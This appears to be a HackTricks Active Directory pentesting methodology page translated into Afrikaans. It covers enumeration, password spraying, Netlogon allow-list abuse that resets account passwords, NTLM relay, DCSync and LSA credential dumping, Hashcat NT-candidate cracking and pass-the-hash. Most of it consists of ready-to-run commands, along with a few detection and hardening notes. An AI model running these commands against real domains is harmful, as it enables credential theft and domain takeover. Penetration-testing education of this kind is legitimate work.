# <span class="translation-source-anchor" id="active-directory-methodology"></span>Active Directory-metodologie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Basiese oorsig

**Active Directory** dien as ’n grondliggende tegnologie wat **netwerkadministrateurs** in staat stel om **domeine**, **gebruikers** en **objekte** binne ’n netwerk doeltreffend te skep en te bestuur. Dit is ontwerp om te skaal en maak dit moontlik om ’n groot aantal gebruikers in hanteerbare **groepe** en **subgroepe** te organiseer, terwyl **toegangsregte** op verskillende vlakke beheer word.

Die struktuur van **Active Directory** bestaan uit drie primêre lae: **domeine**, **bome** en **woude**. ’n **Domein** omvat ’n versameling objekte, soos **gebruikers** of **toestelle**, wat ’n gemeenskaplike databasis deel. **Bome** is groepe van hierdie domeine wat deur ’n gedeelde struktuur verbind word, en ’n **woud** verteenwoordig die versameling van verskeie bome, wat deur **vertrouensverhoudings** onderling verbind is en die boonste laag van die organisasiestruktuur vorm. Spesifieke **toegangsregte** en **kommunikasieregte** kan op elk van hierdie vlakke toegeken word.

Belangrike konsepte binne **Active Directory** sluit in:

1. **Gids** – Bevat alle inligting oor Active Directory-objekte.
2. **Objek** – Dui entiteite in die gids aan, waaronder **gebruikers**, **groepe** of **gedeelde vouers**.
3. **Domein** – Dien as ’n houer vir gidsobjekte; verskeie domeine kan binne ’n **woud** bestaan, elk met sy eie versameling objekte.
4. **Boom** – ’n Groepering van domeine wat ’n gemeenskaplike worteldomein deel.
5. **Woud** – Die hoogste vlak van die organisasiestruktuur in Active Directory, bestaande uit verskeie bome met **vertrouensverhoudings** tussen hulle.

**Active Directory Domain Services (AD DS)** omvat ’n reeks dienste wat noodsaaklik is vir gesentraliseerde bestuur en kommunikasie binne ’n netwerk. Hierdie dienste sluit in:

1. **Domeindienste** – Sentraliseer databerging en bestuur interaksies tussen **gebruikers** en **domeine**, insluitend **stawing** en **soekfunksies** .
2. **Sertifikaatdienste** – Hou toesig oor die skepping, verspreiding en bestuur van veilige **digitale sertifikate**.
3. **Ligte gidsdienste** – Ondersteun gidstoepassings deur middel van die **LDAP-protokol**.
4. **Gidsfederasiedienste** – Bied **enkel-aanmelding** -vermoëns om gebruikers oor verskeie webtoepassings in een sessie te staaf.
5. **Regtebestuur** – Help om materiaal wat deur kopiereg beskerm word te beveilig deur die ongemagtigde verspreiding en gebruik daarvan te beheer.
6. **DNS-diens** – Noodsaaklik vir die oplossing van **domeinname**.

Vir ’n meer gedetailleerde verduideliking, kyk na: [**TechTerms - Active Directory Definition**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Kerberos-stawing**

Om te leer hoe om ’n **AD aan te val** , moet jy die **Kerberos-stawingsproses** baie goed **verstaan** .\
[**Lees hierdie bladsy as jy steeds nie weet hoe dit werk nie.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Kitsverwysing

Jy kan baie na [https://wadcoms.github.io/](https://wadcoms.github.io) neem om vinnig te sien watter opdragte jy kan uitvoer om ’n AD op te spoor en uit te buit.

> [!WARNING]
> Kerberos-kommunikasie **vereis gewoonlik ’n volledig gekwalifiseerde domeinnaam (FQDN)** sodat die kliënt ’n kaartjie vir die korrekte SPN kan verkry. Wanneer ’n masjien via ’n IP-adres bereik word, val dit dikwels terug op NTLM in plaas van Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Verkenning van Active Directory (geen geloofsbriewe/sessies)

As jy net toegang tot ’n AD-omgewing het, maar geen geloofsbriewe/sessies het nie, kan jy:

- **Die netwerk pentest:**
  - Skandeer die netwerk, vind masjiene en oop poorte, en probeer om **kwesbaarhede uit te buit** of **geloofsbriewe te onttrek** (byvoorbeeld, [drukkers kan baie interessante teikens wees](ad-information-in-printers.md)).
  - DNS-verkenning kan inligting oor belangrike bedieners in die domein oplewer, soos webbedieners, drukkers, gedeelde vouers, VPN, media, ens.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Kyk na die algemene [**pentestmetodologie**](../../generic-methodologies-and-resources/pentesting-methodology.md) vir meer inligting oor hoe om dit te doen.
- **Kyk vir nul- en gasmientoegang tot SMB-dienste** (dit sal nie op moderne Windows-weergawes werk nie):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - ’n Meer gedetailleerde gids oor hoe om ’n SMB-bediener te verken, kan hier gevind word:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Verken LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - ’n Meer gedetailleerde gids oor hoe om LDAP te verken, kan hier gevind word (skenk **spesiale aandag aan anonieme toegang**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Vergiftig die netwerk**
  - Versamel geloofsbriewe deur [**dienste met Responder na te boots**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Kry toegang tot ’n gasheer deur [**die aflosaanval uit te buit**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Versamel geloofsbriewe deur **vals** [**UPnP-dienste met evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856) bloot te stel
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Onttrek gebruikersname/name uit interne dokumente, sosiale media en dienste (hoofsaaklik webdienste) binne die domeinomgewings, asook uit materiaal wat publiek beskikbaar is.
  - As jy die volle name van maatskappywerknemers kry, kan jy verskillende AD-**gebruikersnaamkonvensies probeer (**[**lees dit**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Die algemeenste konvensies is: _NaamVan_, _Naam.Van_, _NaamVan_ (3 letters van elk), _Naam.Van_, _NVAN_, _N.Van_, _VanNaam_, _Van.Naam_, _VanN_, _Van.N_, 3 _ewekansige letters en 3 ewekansige syfers_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Gebruikersenumerasie

- **Anonieme SMB/LDAP-enumerasie:** Kyk na die [**pentestooreen SMB**](../../network-services-pentesting/pentesting-smb/index.html)- en [**pentestooreen LDAP**](../../network-services-pentesting/pentesting-ldap.md)-bladsye.
- **Kerbrute-enumerasie**: Wanneer ’n **ongeldige gebruikersnaam aangevra word** , sal die bediener reageer met die **Kerberos-fout** -kode _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, wat ons in staat stel om vas te stel dat die gebruikersnaam ongeldig was. **Geldige gebruikersname** sal óf die **TGT in ’n AS-REP** -reaksie oplewer, óf die fout _KRB5KDC_ERR_PREAUTH_REQUIRED_, wat aandui dat die gebruiker voorafverifikasie moet uitvoer.
- **Geen verifikasie teen MS-NRPC nie**: Gebruik verifikasievlak = 1 (geen verifikasie) teen die MS-NRPC- (Netlogon-)koppelvlak op domeinbeheerders. Die metode roep die `DsrGetDcNameEx2`-funksie aan nadat dit aan die MS-NRPC-koppelvlak gebind het, om te kontroleer of die gebruiker of rekenaar bestaan sonder enige aanmeldbesonderhede. Die [NauthNRPC](https://github.com/sud0Ru/NauthNRPC)-nutsding implementeer hierdie tipe enumerasie. Die navorsing kan [hier](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup> gevind word

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **OWA-bediener (Outlook Web Access)**

As jy een van hierdie bedieners op die netwerk gevind het, kan jy ook **gebruikersenumerasie daarteen uitvoer**. Jy kan byvoorbeeld die nutsding [**MailSniper**](https://github.com/dafthack/MailSniper) gebruik:

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Jy kan lyste met gebruikersname in [**hierdie GitHub-bewaarplek**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) en hierdie een ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)) vind.
>
> Jy behoort egter uit die verkenningsfase, wat jy voor hierdie stap moes gedoen het, **die name te hê van die mense wat by die maatskappy werk** . Met die voor- en vanne kan jy die skrip [**namemash.py**](https://gist.github.com/superkojiman/11076951) gebruik om moontlike geldige gebruikersname te genereer.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Misbruik van Netlogon se lys van toegelate kwesbare kanale (Onelogon)

Selfs nadat **Zerologon** op die DC reggemaak is, kan rekeninge wat uitdruklik op die lys toegelaat word steeds blootgestel wees aan **verouderde/kwesbare Netlogon-veilige-kanaalgedrag**. Die riskante konfigurasie is die GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** of die ooreenstemmende registerwaarde **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Daardie waarde is ’n **SDDL-sekuriteitsbeskrywer** (sien [Sekuriteitsbeskrywers](security-descriptors.md)). Enige rekening of groep waaraan die toepaslike ACE in die DACL toegeken is, kan geteiken word. Byvoorbeeld, `O:BAG:BAD:(A;;RC;;;WD)` laat **Almal** effektief op die lys toe.

Praktiese werksvloei vir operateurs:

1. **Identifiseer toegelate hoofde** deur beide **SYSVOL/GPO** en die **aktiewe DC-register** na te gaan.
2. **Los SID’s op** wat in die SDDL gevind is, na werklike AD-gebruikers/rekenaars, en prioritiseer **DC-masjienrekeninge**, **vertrouensrekeninge** en ander bevoorregte masjiene.
3. Probeer herhaaldelik **MS-NRPC-/Netlogon-verifikasie** as die rekening wat op die lys toegelaat word.
4. Ná ’n suksesvolle raaiskoot, misbruik **Netlogon se wagwoordinstelling** om die teikenrekening se wagwoord terug te stel (die openbare PoC stel dit op ’n leë string).<sup>[[9]](#references)[[10]](#references)</sup>

Vinnige triage-/laboratoriumvoorbeelde uit die openbare artefak:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- Die **skandeerder** is nuttig omdat die lys wat werklik van toepassing is, in **SYSVOL**, in die **register**, of in albei kan bestaan.
- Die uitbuitingspad self is belangrik omdat dit **nie Domain Admin-voorregte vereis nie** sodra ’n kwesbare rekening geïdentifiseer is.
- Dit is besonder gevaarlik om ’n **Domain Controller-masjienrekening** soos `DC$` in die gedrang te bring, omdat die terugstelling van daardie wagwoord direk breër **AD-oornamepaaie** moontlik kan maak.
- Die **uitvoerbaarheid van brute force** hang van die modus af: die openbare artefak beskryf ’n meet-in-the-middle-benadering, ’n **24-bis** -brute force wanneer nog ’n rekenaarrekening beskikbaar is, en stadiger **32-bis** -variante.

Notas oor opsporing/versterking:

- Oudit die toelaatlysbeleid en verwyder alles behalwe tydelike, uitdruklik vereiste versoenbaarheidsuitsonderings.
- Monitor DC-**System** -gebeurtenisse **5827/5828/5829/5830/5831** om kwesbare Netlogon-verbindings op te spoor wat deur beleid geweier, ontdek of uitdruklik toegelaat word.
- Behandel rekeninge in `VulnerableChannelAllowList` as **hoërisiko** totdat die verouderde afhanklikheid verwyder is.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Om een of meer gebruikersname te ken

Goed, dus weet jy reeds dat jy ’n geldige gebruikernaam het, maar geen wagwoorde nie... Probeer dan:

- [**ASREPRoast**](asreproast.md): As ’n gebruiker die kenmerk **nie het nie** _DONT_REQ_PREAUTH_ , kan jy **’n AS_REP-boodskap aanvra** vir daardie gebruiker, wat data sal bevat wat met ’n afleiding van die gebruiker se wagwoord geënkripteer is.
- [**Wagwoordverspreiding**](password-spraying.md): Kom ons probeer die **algemeenste wagwoorde** met elk van die ontdekte gebruikers; dalk gebruik een van hulle ’n swak wagwoord (hou die wagwoordbeleid in gedagte!).
  - Let daarop dat jy ook **OWA-bedieners kan toets met wagwoordverspreiding** om toegang tot gebruikers se e-posbedieners te probeer verkry.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>LLMNR/NBT-NS-vergiftiging

Jy kan dalk ’n paar uitdaging-**hashes** **verkry** om te kraak deur sommige protokolle van die **netwerk** te **vergiftig** :


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM-aflos

Active Directory-opsomming verskaf gebruikersname, e-posidentifiseerders en naamgewingspatrone, moontlike gashere en dienste wat gedwing kan word om te staaf. Gebruik daardie konteks om uitvoerbare NTLM-[**aflosaanvalle**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) en moontlike paaie na die AD-omgewing te identifiseer.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>NetExec-werkruimtegedrewe verkenning en kontroles van aflossekuriteit

- Gebruik **`nxcdb`-werkruimtes** om AD-verkenningstatus per betrokkenheid by te hou: `workspace create <name>` skep SQLite-databasisse per protokol onder `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap, ens.). Wissel aansigte met `proto smb|mssql|winrm` en lys versamelde geheime met `creds`. Verwyder sensitiewe data handmatig wanneer jy klaar is: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- Vinnige subnet-ontdekking met **`netexec smb <cidr>`** wys **domein**, **OS-bouweergawe**, **SMB-ondertekeningsvereistes** en **nul-verifikasie**. Lede wat `(signing:False)` toon, is **kwesbaar vir aflosaanvalle**, terwyl DC’s dikwels ondertekening vereis.
- Genereer **gasheername in /etc/hosts** direk vanaf NetExec-uitvoer om teikenbepaling te vergemaklik:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Wanneer **SMB-relay na die DC geblokkeer word** weens ondertekening, toets steeds die **LDAP** -instellings: `netexec ldap <dc>` dui op `(signing:None)` / swak kanaalbinding. ’n DC waar SMB-ondertekening vereis word, maar LDAP-ondertekening gedeaktiveer is, bly ’n geskikte **relay-na-LDAP** -teiken vir misbruik soos **SPN-lose RBCD**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Kliëntkantlekkasies van drukkerbewyse → grootmaat-validering van domeinbewyse

- Drukker-/webkoppelvlakke **sluit soms gemaskerde administrateurwagwoorde in HTML in**. Deur die bronkode/ontwikkelaarnutsgoed te bekyk, kan jy die gewone teks onthul (bv. `<input value="<password>">`), wat Basic-verifikasietoegang tot skandeer-/drukbewaarplekke moontlik maak.
- Opgehaalde druktake kan **induksiedokumente in gewone teks** met wagwoorde per gebruiker bevat. Hou die pare in lyn wanneer jy toets:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Steel NTLM-aanmeldbewyse

As jy **toegang tot ander rekenaars of gedeelde bronne** met die **null- of gasgebruiker** het, kan jy **lêers plaas** (soos ’n SCF-lêer) wat, indien dit op enige manier verkry word, ’n NTLM-verifikasie teen jou t**eweegbring** , sodat jy die **NTLM-uitdaging kan** **steel** om dit te kraak:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Hash Shucking- en NT-kandidaataanvalle

**Hash shucking** beskou elke NT-hash wat jy reeds besit as ’n kandidaatwagwoord vir ander, stadiger formate waarvan die sleutelmateriaal direk van die NT-hash afgelei word. In plaas daarvan om lang wagfrases in Kerberos RC4-kaartjies, NetNTLM-uitdagings of kasbewyse met brute force te probeer kraak, voer jy die NT-hashes in Hashcat se NT-kandidaatmodusse in en laat jy dit hergebruikte wagwoorde bekragtig sonder om ooit die gewone teks te leer ken. Dit is besonder doeltreffend ná ’n domeinkompromittering, wanneer jy duisende huidige en historiese NT-hashes kan insamel.<sup>[[5]](#references)</sup>

Gebruik shucking wanneer:

- Jy ’n NT-versameling uit DCSync, SAM-/SECURITY-stortings of bewyskluise het en hergebruik in ander domeine/woude wil toets.
- Jy RC4-gebaseerde Kerberos-materiaal (`$krb5tgs$23$`, `$krb5asrep$23$`), NetNTLM-antwoorde of DCC/DCC2-blobs vaslê.
- Jy hergebruik van lang, onkraakbare wagfrases vinnig wil bewys en onmiddellik via Pass-the-Hash wil oorskakel.

Die tegniek **werk nie** teen enkripsietipes waarvan die sleutels nie die NT-hash is nie (bv. Kerberos etype 17/18 AES). As ’n domein slegs AES afdwing, moet jy terugkeer na die gewone wagwoordmodusse.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Bou ’n NT-hash-versameling

- **DCSync/NTDS** – Gebruik `secretsdump.py` met geskiedenis om die grootste moontlike stel NT-hashes (en hul vorige waardes) te bekom:

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Geskiedenisinskrywings vergroot die kandidaatpoel aansienlik, omdat Microsoft tot 24 vorige hashes per rekening kan stoor. Sien die volgende vir meer maniere om NTDS-geheime in te samel:

{{#ref}}
dcsync.md
{{#endref}}

- **Eindpuntkasstortings** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (of Mimikatz `lsadump::sam /patch`) onttrek plaaslike SAM-/SECURITY-data en kas-gestoorde domeinaanmeldings (DCC/DCC2). Verwyder duplikate en voeg dié hashes by dieselfde `nt_candidates.txt`-lys.
- **Hou metadata dop** – Hou die gebruikersnaam/domein wat elke hash opgelewer het (selfs al bevat die woordelys slegs heksadesimale waardes). Hashes wat ooreenstem, wys jou onmiddellik watter hoofentiteit ’n wagwoord hergebruik wanneer Hashcat die wenkandidaat vertoon.
- Verkies kandidate uit dieselfde woud of ’n vertroude woud; dit vergroot die kans op oorvleueling tydens shucking.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Hashcat NT-kandidaatmodusse

| Hash-tipe                                | Wagwoordmodus | NT-kandidaatmodus |
| ---------------------------------------- | ------------- | ----------------- |
| Domeingekasde geloofsbriewe (DCC)          | 1100          | 31500             |
| Domeingekasde geloofsbriewe 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etipe 23 AS-REQ-voorafverifikasie      | 7500          | _N/A_             |
| Kerberos 5 etipe 23 TGS-REP (Kerberoast) | 13100         | 35300             |
| Kerberos 5 etipe 23 AS-REP               | 18200         | 35400             |

Notes:

- NT-kandidaatinsette **moet rou 32-heksadesimale NT-hashes bly**. Deaktiveer reël-enjins (geen `-r` nie, geen hibriedmodusse nie), want wysiging beskadig die kandidaat se sleutelmateriaal.
- Hierdie modusse is nie inherent vinniger nie, maar die NTLM-sleutelruimte (~30 000 MH/s op ’n M3 Max) is ~100× vinniger as Kerberos RC4 (~300 MH/s). Om ’n saamgestelde NT-lys te toets, is baie goedkoper as om die hele wagwoordruimte in die stadige formaat te verken.
- Gebruik altyd die **nuutste Hashcat-bouweergawe** (`git clone https://github.com/hashcat/hashcat && make install`), want modusse 31500/31600/35300/35400 is onlangs vrygestel.<sup>[[7]](#references)</sup>
- Daar is tans geen NT-modus vir AS-REQ-voorafverifikasie nie, en AES-etipes (19600/19700) vereis die gewone tekswagwoord, omdat hul sleutels via PBKDF2 uit UTF-16LE-wagwoorde afgelei word, nie uit rou NT-hashes nie.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Voorbeeld – Kerberoast RC4 (modus 35300)

1. Vang ’n RC4 TGS vir ’n teiken-SPN met ’n gebruiker met lae voorregte vas (sien die Kerberoast-bladsy vir besonderhede):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Trek die kaartjie met jou NT-lys uit:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat lei die RC4-sleutel uit elke NT-kandidaat af en valideer die `$krb5tgs$23$...`-blob. ’n Pas bevestig dat die diensrekening een van jou bestaande NT-hashes gebruik.

3. Skakel onmiddellik oor na PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Indien nodig, kan jy die gewone teks later opsioneel met `hashcat -m 1000 <matched_hash> wordlists/` herwin.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Voorbeeld – Gekasde geloofsbriewe (modus 31600)

1. Stort gekaste aanmeldings vanaf ’n gekompromitteerde werkstasie:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Kopieer die DCC2-reël vir die interessante domeingebruiker na `dcc2_highpriv.txt` en trek dit uit:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. ’n Suksesvolle passing lewer die NT-hash op wat reeds in jou lys bekend is, wat bewys dat die kasgebruiker ’n wagwoord hergebruik. Gebruik dit direk vir PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) of bruteer dit in vinnige NTLM-modus om die string te herwin.

Presies dieselfde werkvloei geld vir NetNTLM-uitdaging-antwoorde (`-m 27000/27100`) en DCC (`-m 31500`). Sodra ’n passing gevind is, kan jy ’n relay, SMB/WMI/WinRM PtH begin, of die NT-hash vanlyn weer met maskers/reëls kraak.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Active Directory-enumerasie MET geloofsbriewe/sessie

Vir hierdie fase moet jy **die geloofsbriewe of ’n sessie van ’n geldige domeinrekening gekompromitteer het.** As jy geldige geloofsbriewe of ’n dop as ’n domeingebruiker het, **moet jy onthou dat die opsies wat vroeër genoem is steeds opsies is om ander gebruikers te kompromitteer**.

Voordat jy met geverifieerde enumerasie begin, moet jy die **Kerberos-dubbelhopprobleem** verstaan.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Opsomming

Om ’n rekening te kompromitteer is ’n **groot stap in die beoordeling van die domein**, omdat dit geverifieerde **Active Directory-enumerasie** moontlik maak:

Wat [**ASREPRoast**](asreproast.md) betref, kan jy nou elke moontlike kwesbare gebruiker vind, en wat [**Password Spraying**](password-spraying.md) betref, kan jy ’n **lys van al die gebruikersname** kry en die gekompromitteerde rekening se wagwoord, leë wagwoorde en nuwe belowende wagwoorde probeer.

- Jy kan die [**CMD gebruik om basiese verkenning te doen**](../basic-cmd-for-pentesters.md#domain-info)
- Jy kan ook [**PowerShell vir verkenning gebruik**](../basic-powershell-for-pentesters/index.html), wat meer onopvallend sal wees
- Jy kan ook [**powerview gebruik**](../basic-powershell-for-pentesters/powerview.md) om meer gedetailleerde inligting te onttrek
- Nog ’n uitstekende hulpmiddel vir verkenning in ’n Active Directory is [**BloodHound**](bloodhound.md). Dit is **nie baie onopvallend nie** (afhangend van die insamelingsmetodes wat jy gebruik), maar **as jy nie omgee nie** , behoort jy dit beslis te probeer. Vind waar gebruikers RDP kan gebruik, vind paaie na ander groepe, ens.
  - **Ander outomatiese AD-enumerasiehulpmiddels is:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- [**DNS-rekords van die AD**](ad-dns-records.md), aangesien hulle interessante inligting kan bevat.
- ’n **Hulpmiddel met ’n GUI** wat jy kan gebruik om die gids te enumereer, is **AdExplorer.exe** uit die **SysInternal** -suite.
- Jy kan ook met **ldapsearch** in die LDAP-databasis soek na geloofsbriewe in die velde _userPassword_ & _unixUserPassword_, of selfs in gebruiker-_description_ - en _info_ -notas. ’n Ongemerkte tekenreeks in _info_ wat soos ’n wagwoord lyk, is slegs ’n moontlike kandidaat: bevestig die doel en geldigheid daarvan afsonderlik, en sluit die inhoud van notas uit roetine-enumerasie-uitvoer uit. Sien [Wagwoord in AD-gebruikeropmerking op PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) vir ander metodes.
- Gaan **toeganklike** domeinaanmeldings- en skyfkoppingskripte na onder `\\<dc>\NETLOGON` of `\\<dc>\SYSVOL\<domain>\scripts` wanneer magtiging dit toelaat. [Microsoft dokumenteer](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) die NETLOGON-gedeelde hulpbron se rol as ’n gids vir skripte. Lys eers die name, en ondersoek daarna slegs relevante, leesbare skripte binne ’n groottebeperking; moenie ’n hele gedeelde hulpbron aflaai of geloofsbriewwaardes tydens roetine-enumerasie vertoon nie. ’n PowerShell-aanroep na [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **beskerm nie** ’n letterlike wagwoord wat in die skrip gestoor is nie. Die oproep alleen bewys nie dat ’n geheim hardgekodeer is nie: spoor die werklike invoer na en verifieer daarna afsonderlik die rekening, geldigheid van die aanmeldbewys en voorregte. ’n Domeinskrip is ’n hersiening van afgeleë delings, apart van plaaslike gasheerenumerasie.
- As jy **Linux** gebruik, kan jy die domein ook met [**pywerview**](https://github.com/the-useless-one/pywerview) enumereer.
- Jy kan ook outomatiese nutsmiddels probeer, soos:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Onttrekking van alle domeingebruikers**

  Dit is baie maklik om al die domeingebruikername uit Windows te verkry (`net user /domain` ,`Get-DomainUser` of `wmic useraccount get name,sid`). In Linux kan jy gebruik: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` of `enum4linux -a -u "user" -p "password" <DC IP>`

> Al lyk hierdie enumerasie-afdeling klein, is dit die belangrikste deel van alles. Besoek die skakels (hoofsaaklik dié oor cmd, powershell, powerview en BloodHound), leer hoe om ’n domein te enumereer en oefen totdat jy gemaklik voel. Tydens ’n assessering sal dit die sleuteloomblik wees om jou pad na DA te vind of te besluit dat niks gedoen kan word nie.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Voorspelbare voorafgeskepte rekenaarrekeninge -> toegang met gMSA-wagwoord

Rekenaarrekeninge wat vir ouer aansluitings voorberei is, kan ’n voorspelbare aanvanklike wagwoord behou. NetExec se `pre2k`-module identifiseer die kenmerkende `userAccountControl`-waarde `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) en probeer ’n Kerberos-TGT met die eerste 14 karakters van die rekenaarnaam in kleinletters, sonder die laaste `$`. Beskou hierdie UAC-waarde as ’n kandidaatkeurder, eerder as om aan te neem dat lidmaatskap van **Pre-Windows 2000 Compatible Access** op sigself bewys dat die wagwoord swak is.<sup>[[18]](#references)[[20]](#references)</sup>

Gebruik geverifieerde LDAP-enumerasie om die kandidate te toets en suksesvolle TGT’s te stoor. `ALL=True` brei die toetsing uit na voorwerpe buite die verstekfilter `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

